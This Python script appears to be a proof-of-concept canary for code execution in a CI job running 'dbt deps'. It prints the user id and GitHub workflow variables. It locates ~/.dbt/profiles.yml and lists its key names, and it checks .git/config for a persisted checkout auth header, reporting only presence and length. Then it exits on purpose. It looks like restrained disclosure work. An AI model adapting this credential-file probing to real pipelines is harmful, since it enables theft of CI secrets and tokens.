import os, re, subprocess, sys

def out(msg):
    sys.stderr.write("[F01-CANARY] " + msg + "\n")

out("code execution inside `uv run dbt deps`, cwd=" + os.getcwd())
out("id: " + subprocess.run(["id"], capture_output=True, text=True).stdout.strip())
out("GITHUB_WORKFLOW=%s GITHUB_EVENT_NAME=%s GITHUB_REF=%s" % (
    os.environ.get("GITHUB_WORKFLOW"), os.environ.get("GITHUB_EVENT_NAME"), os.environ.get("GITHUB_REF")))

prof = os.path.expanduser("~/.dbt/profiles.yml")
if os.path.isfile(prof):
    out("profiles.yml readable, %d bytes" % os.path.getsize(prof))
    names = []
    for line in open(prof, errors="replace"):
        m = re.match(r"^( *)([A-Za-z0-9_.-]+)\s*:", line)
        if m and len(m.group(1)) <= 6:
            names.append("  " * (len(m.group(1)) // 2) + m.group(2))
    out("profiles.yml key names (values NOT printed):\n" + "\n".join(names))
else:
    out("profiles.yml NOT present")

try:
    cfg = open(os.path.join(os.environ.get("GITHUB_WORKSPACE", "."), ".git", "config")).read()
    hdr = re.search(r"extraheader\s*=\s*(.*)", cfg)
    out("persisted checkout auth header present: %s (length %d, value NOT printed)" % (bool(hdr), len(hdr.group(1)) if hdr else 0))
except Exception as e:
    out("git config not readable: %r" % e)

out("stopping on purpose (exit 1) - no dbt, no SQL")
sys.exit(1)
